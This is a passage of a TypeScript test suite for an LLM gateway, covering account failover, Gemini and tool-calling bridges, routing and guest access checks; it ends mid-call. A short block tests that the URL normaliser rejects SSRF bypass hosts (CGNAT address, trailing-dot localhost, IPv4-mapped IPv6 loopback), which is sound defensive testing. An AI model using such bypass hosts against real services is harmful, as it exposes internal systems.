        headers: { origin: "http://localhost:3000", "content-type": "application/json" },
        body: JSON.stringify({ preset: "zroute-prod", style: "openai", baseURL, apiKey: "zr_guest_nope" }),
      });
      expect(guestPost.status).toBe(403);

      const guestDel = await appRouter.request(`/organizations/${seededOrgId}/zen/gateway`, {
        method: "DELETE",
        headers: { origin: "http://localhost:3000" },
      });
      expect(guestDel.status).toBe(403);
    } finally {
      mockServer.stop(true);
      await clearOrgLiveGateway(handle.db, seededOrgId);
    }
  });

  test("ZRoute multi-account pool, 429 cooldown vs 401 auth recovery, native Gemini bridge, routing tiers, playground, guest channel isolation, and bridge 400 validation", async () => {
    const prevPrivateFlag = process.env.MODEL_ENDPOINTS_PRIVATE;
    process.env.MODEL_ENDPOINTS_PRIVATE = "true";

    const [ownerUser] = await handle.db
      .select({ id: schema.users.id, name: schema.users.name, email: schema.users.email })
      .from(schema.users)
      .where(eq(schema.users.email, "harry.phan@commandoss.com"))
      .limit(1);
    const [guestUser] = await handle.db
      .select({ id: schema.users.id, name: schema.users.name, email: schema.users.email })
      .from(schema.users)
      .where(eq(schema.users.email, "guest@partner.example"))
      .limit(1);
    expect(ownerUser).toBeDefined();
    expect(guestUser).toBeDefined();

    let acctAMode: "429" | "401" | "ok" = "429";
    const seenPaths: string[] = [];
    const seenGeminiHeaders: Array<string | null> = [];

    const poolServer = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      async fetch(req) {
        const url = new URL(req.url);
        seenPaths.push(url.pathname);

        if (req.method === "GET" && url.pathname === "/acct-a/openai/v1/models") {
          if (acctAMode === "401") {
            return Response.json({ error: { message: "Invalid A key" } }, { status: 401 });
          }
          return Response.json({
            object: "list",
            data: [{ id: "zroute/primary-a", display_name: "Primary A" }],
          });
        }

        if (req.method === "POST" && url.pathname === "/acct-a/openai/v1/chat/completions") {
          if (acctAMode === "429") {
            return Response.json(
              { error: { message: "Rate limit hit on A" } },
              { status: 429, headers: { "retry-after": "45" } },
            );
          }
          if (acctAMode === "401") {
            return Response.json({ error: { message: "Unauthorized A key" } }, { status: 401 });
          }
          const sse = [
            `data: ${JSON.stringify({ model: "zroute/primary-a", choices: [{ delta: { content: "Reply from A." } }] })}\n\n`,
            `data: ${JSON.stringify({ choices: [{ finish_reason: "stop" }], usage: { prompt_tokens: 12, completion_tokens: 4 } })}\n\n`,
            `data: [DONE]\n\n`,
          ].join("");
          return new Response(sse, { headers: { "content-type": "text/event-stream" } });
        }

        if (req.method === "GET" && url.pathname === "/acct-b/openai/v1/models") {
          return Response.json({
            object: "list",
            data: [{ id: "zroute/backup-b", display_name: "Backup B" }],
          });
        }

        if (req.method === "POST" && url.pathname === "/acct-b/openai/v1/chat/completions") {
          const sse = [
            `data: ${JSON.stringify({ model: "zroute/backup-b", choices: [{ delta: { content: "Failover reply from B." } }] })}\n\n`,
            `data: ${JSON.stringify({ choices: [{ finish_reason: "stop" }], usage: { prompt_tokens: 15, completion_tokens: 6 } })}\n\n`,
            `data: [DONE]\n\n`,
          ].join("");
          return new Response(sse, { headers: { "content-type": "text/event-stream" } });
        }

        if (req.method === "GET" && url.pathname === "/gemini/v1beta/models") {
          seenGeminiHeaders.push(req.headers.get("x-goog-api-key"));
          return Response.json({
            models: [{ name: "models/gemini-2.5-flash", displayName: "Gemini 2.5 Flash" }],
          });
        }

        if (
          req.method === "POST" &&
          url.pathname.startsWith("/gemini/v1beta/models/") &&
          url.pathname.endsWith(":streamGenerateContent")
        ) {
          seenGeminiHeaders.push(req.headers.get("x-goog-api-key"));
          const sse = [
            `data: ${JSON.stringify({
              candidates: [{ content: { parts: [{ text: "Gemini native bridge OK." }] }, finishReason: "STOP" }],
              usageMetadata: { promptTokenCount: 11, candidatesTokenCount: 5 },
            })}\n\n`,
          ].join("");
          return new Response(sse, { headers: { "content-type": "text/event-stream" } });
        }

        return new Response("Not Found", { status: 404 });
      },
    });

    const baseOrigin = `http://127.0.0.1:${poolServer.port}`;
    const makeRouter = (actor: { id: string; name: string; email: string }) => {
      const deps = {
        db: handle.db,
        auth: {
          api: {
            getSession: async () => ({
              user: { id: actor.id, name: actor.name, email: actor.email },
              session: { id: `sess_${actor.id}` },
            }),
          },
        },
        config: { PUBLIC_URL: "http://localhost:3000", NODE_ENV: "test", AGENTES_SECRET: "test-secret" },
        adapters: {
          keyWrapper,
          legacyKeyWrappers: [],
          pubsub: createMemoryPubSub(),
        },
      } as unknown as Parameters<typeof zenAppRoutes>[0];
      return {
        zen: zenAppRoutes(deps),
        chat: chatRoutes(deps as unknown as Parameters<typeof chatRoutes>[0]),
      };
    };

    const ownerRouters = makeRouter(ownerUser!);
    const guestRouters = makeRouter(guestUser!);
    const postHeaders = { origin: "http://localhost:3000", "content-type": "application/json" };

    try {
      await clearOrgLiveGateway(handle.db, seededOrgId);

      // 1. Gateway view exposes 15 presets and 5 harness setup snippets
      const initialRes = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway`);
      expect(initialRes.status).toBe(200);
      const initialView = (await initialRes.json()) as {
        presets: Array<{ id: string }>;
        setupSnippets: Array<{ tool: string; unix: string; powershell: string; prompt: string }>;
      };
      expect(initialView.presets.length).toBe(15);
      expect(initialView.setupSnippets.map((s) => s.tool)).toEqual(["claude-code", "codex", "opencode", "zed", "curl"]);

      // 2. Add Account A (429 with Retry-After) + Account B -> failover marks A paused_rate_limit while staying healthy
      const addARes = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/accounts`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({
          accountId: "acct_pool_a",
          label: "Account A Primary",
          preset: "zroute-prod",
          style: "openai",
          baseURL: `${baseOrigin}/acct-a/openai`,
          apiKey: "zr_acct_a_1111",
          defaultModel: "zroute/primary-a",
          priority: 10,
        }),
      });
      expect(addARes.status).toBe(200);

      const addBRes = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/accounts`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({
          accountId: "acct_pool_b",
          label: "Account B Backup",
          preset: "zroute-dev",
          style: "openai",
          baseURL: `${baseOrigin}/acct-b/openai`,
          apiKey: "zr_acct_b_2222",
          defaultModel: "zroute/backup-b",
          priority: 20,
        }),
      });
      expect(addBRes.status).toBe(200);

      const test429Res = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/test-chat`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({ prompt: "Check 429 pool failover" }),
      });
      expect(test429Res.status).toBe(200);
      const test429Json = (await test429Res.json()) as { ok: boolean; reply: string; failoverCount: number };
      expect(test429Json.ok).toBe(true);
      expect(test429Json.reply).toBe("Failover reply from B.");
      expect(test429Json.failoverCount).toBeGreaterThanOrEqual(1);

      const after429View = (await (
        await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway`)
      ).json()) as {
        accounts: Array<{
          id: string;
          status: string;
          statusDetail: string | null;
          capacity: string;
          cooldownRemainingSec: number;
        }>;
      };
      const acctA429 = after429View.accounts.find((a) => a.id === "acct_pool_a");
      expect(acctA429?.status).toBe("healthy");
      expect(acctA429?.capacity).toBe("paused_rate_limit");
      expect(acctA429?.cooldownRemainingSec).toBeGreaterThan(0);

      // 3. Clear cooldown, trigger 401 auth error -> failover to B + mark auth_error, then sync recovers healthy
      const clearCdRes = await ownerRouters.zen.request(
        `/organizations/${seededOrgId}/zen/gateway/accounts/acct_pool_a/state`,
        {
          method: "POST",
          headers: postHeaders,
          body: JSON.stringify({ clearCooldown: true }),
        },
      );
      expect(clearCdRes.status).toBe(200);

      acctAMode = "401";
      const test401Res = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/test-chat`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({ prompt: "Check 401 auth failover" }),
      });
      expect(test401Res.status).toBe(200);
      const test401Json = (await test401Res.json()) as { ok: boolean; reply: string; failoverCount: number };
      expect(test401Json.reply).toBe("Failover reply from B.");
      expect(test401Json.failoverCount).toBeGreaterThanOrEqual(1);

      const after401View = (await (
        await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway`)
      ).json()) as {
        accounts: Array<{ id: string; status: string; statusDetail: string | null }>;
      };
      const acctA401 = after401View.accounts.find((a) => a.id === "acct_pool_a");
      expect(acctA401?.status).toBe("auth_error");
      expect(acctA401?.statusDetail).toContain("Unauthorized A key");

      acctAMode = "ok";
      const syncARes = await ownerRouters.zen.request(
        `/organizations/${seededOrgId}/zen/gateway/accounts/acct_pool_a/sync`,
        { method: "POST", headers: postHeaders },
      );
      expect(syncARes.status).toBe(200);
      const syncAJson = (await syncARes.json()) as {
        ok: boolean;
        view: { accounts: Array<{ id: string; status: string; capacity: string }> };
      };
      expect(syncAJson.ok).toBe(true);
      expect(syncAJson.view.accounts.find((a) => a.id === "acct_pool_a")?.status).toBe("healthy");

      // 4. Native Gemini bridge probe (/v1beta/models + x-goog-api-key) + parallel Playground (:streamGenerateContent?alt=sse)
      const geminiProbeRes = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/probe`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({
          baseURL: `${baseOrigin}/gemini/v1beta`,
          style: "gemini",
          preset: "gemini",
          apiKey: "AIzaSyMockGeminiKey0001",
        }),
      });
      expect(geminiProbeRes.status).toBe(200);
      const geminiProbeJson = (await geminiProbeRes.json()) as {
        ok: boolean;
        models: Array<{ id: string }>;
      };
      expect(geminiProbeJson.ok).toBe(true);
      expect(geminiProbeJson.models.map((m) => m.id)).toContain("gemini-2.5-flash");
      expect(seenGeminiHeaders).toContain("AIzaSyMockGeminiKey0001");

      const addGemRes = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/accounts`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({
          accountId: "acct_pool_gemini",
          label: "Gemini Native Pool",
          preset: "gemini",
          style: "gemini",
          baseURL: `${baseOrigin}/gemini/v1beta`,
          apiKey: "AIzaSyMockGeminiKey0001",
          defaultModel: "gemini-2.5-flash",
          priority: 30,
        }),
      });
      expect(addGemRes.status).toBe(200);

      const pgRes = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/playground`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({
          prompt: "Compare A, B, and Gemini in one line.",
          columns: [
            { label: "A", accountId: "acct_pool_a", model: "zroute/primary-a" },
            { label: "Gemini", accountId: "acct_pool_gemini", model: "gemini-2.5-flash" },
          ],
        }),
      });
      expect(pgRes.status).toBe(200);
      const pgJson = (await pgRes.json()) as {
        live: boolean;
        columns: Array<{ ok: boolean; live: boolean; reply: string; ttftMs: number | null; latencyMs: number }>;
      };
      expect(pgJson.live).toBe(true);
      expect(pgJson.columns.length).toBe(2);
      expect(pgJson.columns[0]?.reply).toBe("Reply from A.");
      expect(pgJson.columns[1]?.reply).toBe("Gemini native bridge OK.");
      expect(pgJson.columns.every((col) => col.ok && col.live && col.latencyMs >= 0)).toBe(true);
      expect(seenPaths.some((p) => p.includes(":streamGenerateContent"))).toBe(true);

      // 5. Routing tiers persist across GET /zen/gateway
      const routingSaveRes = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/routing`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({
          coding: {
            primary: { accountId: "acct_pool_b", model: "zroute/backup-b" },
            fallbacks: [{ accountId: "acct_pool_a", model: "zroute/primary-a" }],
          },
        }),
      });
      expect(routingSaveRes.status).toBe(200);
      const routingView = (await (
        await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway`)
      ).json()) as {
        routing: {
          coding: { primary: { accountId: string; model: string } | null; fallbacks: Array<{ accountId: string }> };
        };
      };
      expect(routingView.routing.coding.primary?.accountId).toBe("acct_pool_b");
      expect(routingView.routing.coding.fallbacks.map((f) => f.accountId)).toEqual(["acct_pool_a"]);

      // 6. Guest RBAC blocks GET + all 7 new pool/routing/playground/mint endpoints with HTTP 403,
      // and malformed JSON / invalid schema returns HTTP 400 (never 500)
      const guestGetGateway = await guestRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway`);
      expect(guestGetGateway.status).toBe(403);

      const guestChecks: Array<[string, string, unknown?]> = [
        ["POST", `/organizations/${seededOrgId}/zen/gateway/accounts`, { baseURL: "https://api.zroute.ai/openai" }],
        ["POST", `/organizations/${seededOrgId}/zen/gateway/accounts/acct_pool_a/sync`, {}],
        ["POST", `/organizations/${seededOrgId}/zen/gateway/accounts/acct_pool_a/state`, { enabled: false }],
        ["DELETE", `/organizations/${seededOrgId}/zen/gateway/accounts/acct_pool_a`],
        ["POST", `/organizations/${seededOrgId}/zen/gateway/routing`, {}],
        ["POST", `/organizations/${seededOrgId}/zen/gateway/playground`, { prompt: "hi" }],
        ["POST", `/organizations/${seededOrgId}/zen/gateway/mint-gemini-free`, {}],
      ];
      for (const [method, path, payload] of guestChecks) {
        const res = await guestRouters.zen.request(path, {
          method,
          headers: postHeaders,
          body: payload !== undefined ? JSON.stringify(payload) : undefined,
        });
        expect(res.status).toBe(403);
      }

      const badJsonAcct = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/accounts`, {
        method: "POST",
        headers: postHeaders,
        body: "{bad",
      });
      expect(badJsonAcct.status).toBe(400);

      const badSchemaAcct = await ownerRouters.zen.request(`/organizations/${seededOrgId}/zen/gateway/accounts`, {
        method: "POST",
        headers: postHeaders,
        body: JSON.stringify({ baseURL: "" }),
      });
      expect(badSchemaAcct.status).toBe(400);

      // SSRF host hardening + curl snippet /v1 deduplication
      expect(() => normalizeGatewayBaseUrl("https://100.64.0.1/v1", false)).toThrow();
      expect(() => normalizeGatewayBaseUrl("https://localhost./v1", false)).toThrow();
      expect(() => normalizeGatewayBaseUrl("https://[::ffff:127.0.0.1]/v1", false)).toThrow();
      const openAiSnippets = buildClientSetupSnippets({ baseURL: "https://api.openai.com/v1", style: "openai" });
      const curlSnippet = openAiSnippets.find((s) => s.tool === "curl");
      expect(curlSnippet?.unix).toContain("https://api.openai.com/v1/chat/completions");
      expect(curlSnippet?.unix).not.toContain("/v1/v1/");

      // 7. Casual "hi now ?" in cleared Demo mode avoids fake ergo-byoc-mac-studio-01 canned template and legacy model labels
      await clearOrgLiveGateway(handle.db, seededOrgId);
      const demoWrapped = wrapWithZenDemoProviders(
        handle.db,
        createModelProviders({ version: "0.0.0-test" }),
        keyWrapper,
      );
      const casualReply = await demoWrapped.anthropic!.stream(
        {
          model: "claude-sonnet-5-5",
          system: "You are @ada, Staff Engineer.",
          messages: [{ role: "user", content: "hi now ?" }],
          maxTokens: 200,
        },
        { apiKey: `${ZEN_DEMO_KEY_PREFIX}casual-demo`, onDelta: () => {} },
      );
      expect(casualReply.model).toBe("zroute-demo (offline fallback)");
      expect(casualReply.text).not.toContain("ergo-byoc-mac-studio-01");
      expect(casualReply.text.length).toBeGreaterThan(10);

      // 8. GPUI bridge /demo/chat and /demo/chat/stream reject empty/missing prompt with HTTP 400 invalid_request
      const bridge = zenGpuiBridgeRoutes({ db: handle.db, adapters: { keyWrapper } });
      const badChat = await bridge.request("/demo/chat", {
        method: "POST",
        headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
        body: JSON.stringify({ prompt: "   " }),
      });
      expect(badChat.status).toBe(400);
      const badChatJson = (await badChat.json()) as { error: { code: string } };
      expect(badChatJson.error.code).toBe("invalid_request");

      const badStream = await bridge.request("/demo/chat/stream", {
        method: "POST",
        headers: { "content-type": "application/json", "x-ergo-org-id": seededOrgId },
        body: "{}",
      });
      expect(badStream.status).toBe(400);

      // 9. External Guest chatRoutes channel isolation: only #client-shared visible; #release-2-4 returns HTTP 403
      const guestChannelsRes = await guestRouters.chat.request(`/organizations/${seededOrgId}/channels`);
      expect(guestChannelsRes.status).toBe(200);
      const guestChannelsJson = (await guestChannelsRes.json()) as {
        channels: Array<{ id: string; name: string }>;
      };
      expect(guestChannelsJson.channels.map((ch) => ch.name)).toEqual(["client-shared"]);

      const [releaseChannel] = await handle.db
        .select({ id: schema.channels.id })
        .from(schema.channels)
        .where(and(eq(schema.channels.orgId, seededOrgId), eq(schema.channels.name, "release-2-4")))
        .limit(1);
      expect(releaseChannel).toBeDefined();

      const guestReadRelease = await guestRouters.chat.request(
        `/organizations/${seededOrgId}/channels/${releaseChannel!.id}/messages`,
      );
      expect(guestReadRelease.status).toBe(403);

      const guestPostRelease = await guestRouters.chat.request(
        `/organizations/${seededOrgId}/channels/${releaseChannel!.id}/messages`,
        {
          method: "POST",
          headers: postHeaders,
          body: JSON.stringify({ body: "should fail 403" }),
        },
      );
      expect(guestPostRelease.status).toBe(403);

      const guestJoinRelease = await guestRouters.chat.request(
        `/organizations/${seededOrgId}/channels/${releaseChannel!.id}/join`,
        {
          method: "POST",
          headers: postHeaders,
        },
      );
      expect(guestJoinRelease.status).toBe(403);

      const guestCardRelease = await guestRouters.chat.request(
        `/organizations/${seededOrgId}/channels/${releaseChannel!.id}/card`,
      );
      expect(guestCardRelease.status).toBe(403);
    } finally {
      if (prevPrivateFlag === undefined) {
        delete process.env.MODEL_ENDPOINTS_PRIVATE;
      } else {
        process.env.MODEL_ENDPOINTS_PRIVATE = prevPrivateFlag;
      }
      poolServer.stop(true);
      await clearOrgLiveGateway(handle.db, seededOrgId);
    }
  });

  test("offline router silence/routing, custom bot identity, 3-bridge tool calling, and real provider_credentials fallback", async () => {
    await clearOrgLiveGateway(handle.db, seededOrgId);
    const wrapped = wrapWithZenDemoProviders(handle.db, createModelProviders({ version: "0.0.0-test" }), keyWrapper);
    const anthropic = wrapped.anthropic!;

    const routerSchema = {
      type: "object",
      properties: {
        addressee: { type: "string", enum: ["ada", "theo", "coderbot", "tâm", "none"] },
        needs_agent: { type: "number" },
        for_everyone: { type: "number" },
        reason: { type: "string" },
      },
    };
    const canonicalHeader = [
      "Agents:",
      "- @ada: Ada, Staff Engineer",
      "- @theo: Theo, QA Verifier",
      "- @coderbot: CoderBot. Helper",
      "- @tâm: Tâm, Reviewer",
      "",
    ].join("\n");

    const runRouteWithRes = async (promptBlock: string, model = "claude-haiku-5-5") => {
      const res = await anthropic.stream(
        {
          model,
          maxTokens: 256,
          system: "Route the incoming room message accurately.",
          messages: [{ role: "user", content: promptBlock }],
          outputSchema: routerSchema,
        },
        { apiKey: `${ZEN_DEMO_KEY_PREFIX}router-test`, onDelta: () => {} },
      );
      return { res, decision: JSON.parse(res.text) as { addressee: string; needs_agent: number; reason: string } };
    };
    const runRoute = async (promptBlock: string) => (await runRouteWithRes(promptBlock)).decision;

    const humanRoute = await runRouteWithRes(`${canonicalHeader}<message>[Harry]: chat something here</message>`);
    expect(humanRoute.res.model).toBe("zroute-demo (offline fallback)");
    const humanChat = humanRoute.decision;
    expect(humanChat.addressee).toBe("none");
    expect(humanChat.needs_agent).toBeLessThan(0.1);

    const negatedAda = await runRoute(
      `${canonicalHeader}<message>[Henry]: Can u coding something also i dont chat with ada i chat henry</message>`,
    );
    expect(negatedAda.addressee).toBe("none");
    expect(negatedAda.needs_agent).toBeLessThan(0.1);

    const multiNegated = await runRoute(`${canonicalHeader}<message>[Harry]: don't ask @theo or @ada</message>`);
    expect(multiNegated.addressee).toBe("none");
    expect(multiNegated.needs_agent).toBeLessThan(0.1);

    const unicodeRoute = await runRoute(`${canonicalHeader}<message>[Harry]: Tâm ơi review giúp</message>`);
    expect(unicodeRoute.addressee).toBe("tâm");

    const punctuationNameRoute = await runRoute(`${canonicalHeader}<message>[Harry]: CoderBot status?</message>`);
    expect(punctuationNameRoute.addressee).toBe("coderbot");

    const directName = await runRoute(`${canonicalHeader}<message>[Henry]: Hi ada</message>`);
    expect(directName.addressee).toBe("ada");
    expect(directName.needs_agent).toBeGreaterThanOrEqual(0.9);

    const brunoFalseNeg = await runRoute(`${canonicalHeader}<message>[Henry]: hi bruno @ada</message>`);
    expect(brunoFalseNeg.addressee).toBe("ada");

    const customMention = await runRoute(`${canonicalHeader}<message>[Harry]: @coderbot run build</message>`);
    expect(customMention.addressee).toBe("coderbot");

    const soloDm = await runRoute(
      `${canonicalHeader}This person is the only one here with @coderbot\n\n<message>[Harry]: status?</message>`,
    );
    expect(soloDm.addressee).toBe("coderbot");

    // Custom bot identity in offline mode without canned Mac Studio fake output
    const customReply = await anthropic.stream(
      {
        model: "claude-sonnet-5-5",
        system: "You are CoderBot (@coderbot), Release Helper, an AI agent of this organization.",
        messages: [{ role: "user", content: "status?" }],
        maxTokens: 200,
      },
      { apiKey: `${ZEN_DEMO_KEY_PREFIX}custom-bot-test`, onDelta: () => {} },
    );
    expect(customReply.text).toContain("@coderbot");
    expect(customReply.text).toContain("offline demo mode");
    expect(customReply.text).not.toContain("ergo-byoc-mac-studio-01");
    expect(customReply.text).not.toContain("claude-sonnet-5-5");

    // Full tool calling (tools + tool_use + tool_result + stopReason: "tool_use") across OpenAI, Anthropic, and Gemini bridges
    const seenToolRequests: Array<{ style: string; url: string; body: Record<string, unknown> }> = [];
    const toolDefs = [
      {
        name: "list_files",
        description: "List workspace directory entries",
        inputSchema: {
          type: "object",
          properties: { dir: { type: "string" } },
          required: ["dir"],
          additionalProperties: false,
        },
      },
    ];
    const toolMessages = [
      { role: "user" as const, content: "Inspect src files" },
      {
        role: "assistant" as const,
        content: [{ type: "tool_use" as const, id: "call_prev_1", name: "list_files", input: { dir: "packages" } }],
      },
      {
        role: "user" as const,
        content: [{ type: "tool_result" as const, toolUseId: "call_prev_1", content: "packages/engine" }],
      },
    ];

    for (const spec of [
      {
        style: "openai" as const,
        baseURL: "https://mock-tools.local/openai/v1",
        model: "gpt-4.1-mini",
        payload: {
          model: "gpt-4.1-mini",
          choices: [
            {
              message: {
                role: "assistant",
                content: null,
                tool_calls: [
                  { id: "call_oai_1", type: "function", function: { name: "list_files", arguments: '{"dir":"src"}' } },
                ],
              },
              finish_reason: "tool_calls",
            },
          ],
          usage: { prompt_tokens: 20, completion_tokens: 10 },
        },
      },
      {
        style: "anthropic" as const,
        baseURL: "https://mock-tools.local/anthropic",
        model: "claude-sonnet-4-6",
        payload: {
          model: "claude-sonnet-4-6",
          content: [
            { type: "text", text: "Listing src" },
            { type: "tool_use", id: "toolu_ant_1", name: "list_files", input: { dir: "src" } },
          ],
          stop_reason: "tool_use",
          usage: { input_tokens: 22, output_tokens: 12 },
        },
      },
      {
        style: "gemini" as const,
        baseURL: "https://mock-tools.local/gemini",
        model: "gemini-2.5-flash",
        payload: {
          modelVersion: "gemini-2.5-flash",
          candidates: [
            {
              content: {
                parts: [{ functionCall: { name: "list_files", args: { dir: "src" } } }],
              },
              finishReason: "STOP",
            },
          ],
          usageMetadata: { promptTokenCount: 18, candidatesTokenCount: 8 },
        },
      },
    ]) {
      const mockFetch = (async (input: string | URL | Request, init?: RequestInit) => {
        const body = JSON.parse(String(init?.body ?? "{}")) as Record<string, unknown>;
        seenToolRequests.push({ style: spec.style, url: String(input), body });
        return new Response(JSON.stringify(spec.payload), {
          status: 200,
          headers: { "content-type": "application/json" },
        });
      }) as unknown as typeof fetch;

      const result = await performGatewayAttempt({
        baseURL: spec.baseURL,
        style: spec.style,
        apiKey: "test-tool-key-1234",
        model: spec.model,
        request: {
          model: spec.model,
          system: "You are a coding assistant.",
          tools: toolDefs,
          messages: toolMessages,
          maxTokens: 256,
        },
        allowPrivate: true,
        httpFetch: mockFetch,
        onDelta: () => {},
      });

      expect(result.stopReason).toBe("tool_use");
      expect(result.content).toContainEqual(
        expect.objectContaining({ type: "tool_use", name: "list_files", input: { dir: "src" } }),
      );
    }

    const oaiReq = seenToolRequests.find((r) => r.style === "openai")!;
    expect(Array.isArray(oaiReq.body.tools)).toBe(true);
    expect(JSON.stringify(oaiReq.body.messages)).toContain('"tool_call_id":"call_prev_1"');

    const antReq = seenToolRequests.find((r) => r.style === "anthropic")!;
    expect(Array.isArray(antReq.body.tools)).toBe(true);
    expect(JSON.stringify(antReq.body.messages)).toContain('"tool_use_id":"call_prev_1"');

    const gemReq = seenToolRequests.find((r) => r.style === "gemini")!;
    expect(JSON.stringify(gemReq.body.tools)).toContain("functionDeclarations");
    expect(JSON.stringify(gemReq.body.contents)).toContain("functionResponse");

    // Non-demo org provider_credentials fallback decrypts org key when no live gateway is set
    const savedCred = await createCredential(
      handle.db,
      keyWrapper,
      "user_zen_harry",
      seededOrgId,
      { provider: "openai", label: "Real OpenAI Fallback", apiKey: "sk-real-fallback-test-0001" },
      {
        fetch: (async () => new Response(JSON.stringify({ data: [] }), { status: 200 })) as unknown as typeof fetch,
        net: { allowPrivate: true },
      },
    );
    try {
      const capturedFallbackCalls: Array<{ model: string; apiKey: string }> = [];
      const mockDefaults = createModelProviders({ version: "0.0.0-test" });
      mockDefaults.openai = {
        id: "openai",
        async stream(request, options) {
          capturedFallbackCalls.push({ model: request.model, apiKey: options.apiKey });
          options.onDelta("Live org OpenAI key executed.");
          return {
            text: "Live org OpenAI key executed.",
            content: [{ type: "text", text: "Live org OpenAI key executed." }],
            model: request.model,
            stopReason: "end_turn",
            usage: { inputTokens: 10, outputTokens: 6, cacheReadTokens: 0, cacheWriteTokens: 0 },
          };
        },
      };
      const wrappedFallback = wrapWithZenDemoProviders(handle.db, mockDefaults, keyWrapper);
      const fallbackRes = await wrappedFallback.anthropic!.stream(
        {
          model: "claude-haiku-5-5",
          system: "You are Ada (@ada), Staff Engineer, an AI agent of this organization.",
          messages: [{ role: "user", content: "@ada check production queue" }],
          maxTokens: 128,
        },
        { apiKey: `${ZEN_DEMO_KEY_PREFIX}agent-placeholder`, onDelta: () => {} },
      );
      expect(fallbackRes.text).toBe("Live org OpenAI key executed.");
      expect(fallbackRes.model).toBe("gpt-4.1-mini");
      expect(capturedFallbackCalls).toEqual([{ model: "gpt-4.1-mini", apiKey: "sk-real-fallback-test-0001" }]);
    } finally {
      await handle.db.delete(schema.providerCredentials).where(eq(schema.providerCredentials.id, savedCred.id));
    }

    // Empty unseeded DB fallback must not crash UUID queries with "org_zen_default"
    const emptyDbHandle = await createTestDatabase();
    try {
      const emptyWrapped = wrapWithZenDemoProviders(
        emptyDbHandle.db,
        createModelProviders({ version: "0.0.0-test" }),
        keyWrapper,
      );
      const emptyRouteRes = await emptyWrapped.anthropic!.stream(
        {
          model: "claude-haiku-5-5",
          maxTokens: 128,
          system: "Route",
          messages: [{ role: "user", content: `${canonicalHeader}<message>[Harry]: chat here</message>` }],
          outputSchema: routerSchema,
        },
        { apiKey: `${ZEN_DEMO_KEY_PREFIX}empty-db`, onDelta: () => {} },
      );
      expect(JSON.parse(emptyRouteRes.text)).toMatchObject({ addressee: "none" });
      expect(emptyRouteRes.model).toBe("zroute-demo (offline fallback)");

      const emptyChatRes = await emptyWrapped.anthropic!.stream(
        {
          model: "claude-sonnet-5-5",
          maxTokens: 128,
          system: "You are Helper (@helper), an AI agent of this organization.",
          messages: [{ role: "user", content: "@helper hi" }],
        },
        { apiKey: `${ZEN_DEMO_KEY_PREFIX}empty-db`, onDelta: () => {} },
      );
      expect(emptyChatRes.text).toContain("@helper");
      expect(emptyChatRes.text).toContain("offline demo mode");
    } finally {
      await emptyDbHandle.close();
    }

    // SSE tool-calling trailing frame + repeated function.name dedupe, Gemini array response, and JSON null rejection
    const sseChunks = [
      'data: {"choices":[{"delta":{"tool_calls":[{"index":0,"id":"call_sse_1","function":{"name":"list_files","arguments":"{\\"dir\\":"}}]}}]}\n\n',
      'data: {"choices":[{"delta":{"tool_calls":[{"index":0,"function":{"name":"list_files","arguments":"\\"src\\"}"}}]},"finish_reason":"tool_calls"}]}',
    ];
    const sseFetch = (async () =>
      new Response(
        new ReadableStream({
          start(controller) {
            const enc = new TextEncoder();
            for (const c of sseChunks) controller.enqueue(enc.encode(c));
            controller.close();
          },
        }),
        { status: 200, headers: { "content-type": "text/event-stream" } },
      )) as unknown as typeof fetch;

    const sseToolRes = await performGatewayAttempt({
      baseURL: "https://mock-tools.local/openai/v1",
      style: "openai",
      apiKey: "test-sse-key",
      model: "gpt-4.1-mini",
      request: {
        model: "gpt-4.1-mini",
        system: "",
        tools: toolDefs,
        messages: [{ role: "user", content: "list src" }],
        maxTokens: 128,
      },
      allowPrivate: true,
      httpFetch: sseFetch,
      onDelta: () => {},
    });
    expect(sseToolRes.stopReason).toBe("tool_use");
    expect(sseToolRes.content).toContainEqual({
      type: "tool_use",
      id: "call_sse_1",
      name: "list_files",
      input: { dir: "src" },
    });

    const gemArrayFetch = (async () =>
      new Response(
        JSON.stringify([
          { modelVersion: "gemini-2.5-flash", candidates: [{ content: { parts: [{ text: "Part 1 " }] } }] },
          {
            candidates: [{ content: { parts: [{ functionCall: { name: "list_files", args: { dir: "src" } } }] } }],
          },
        ]),
        { status: 200, headers: { "content-type": "application/json" } },
      )) as unknown as typeof fetch;
    const gemArrayRes = await performGatewayAttempt({
      baseURL: "https://mock-tools.local/gemini",
      style: "gemini",
      apiKey: "test-gem-array",
      model: "gemini-2.5-flash",
      request: {
        model: "gemini-2.5-flash",
        system: "",
        tools: toolDefs,
        messages: [{ role: "user", content: "list src" }],
        maxTokens: 128,
      },
      allowPrivate: true,
      httpFetch: gemArrayFetch,
      onDelta: () => {},
    });
    expect(gemArrayRes.text).toBe("Part 1 ");
    expect(gemArrayRes.stopReason).toBe("tool_use");
    expect(gemArrayRes.content).toContainEqual(
      expect.objectContaining({ type: "tool_use", name: "list_files", input: { dir: "src" } }),
    );

    const nullJsonFetch = (async () =>
      new Response("null", {
        status: 200,
        headers: { "content-type": "application/json" },
      })) as unknown as typeof fetch;
    await expect(
      performGatewayAttempt({
        baseURL: "https://mock-tools.local/openai/v1",
        style: "openai",
        apiKey: "test-null-key",
        model: "gpt-4.1-mini",
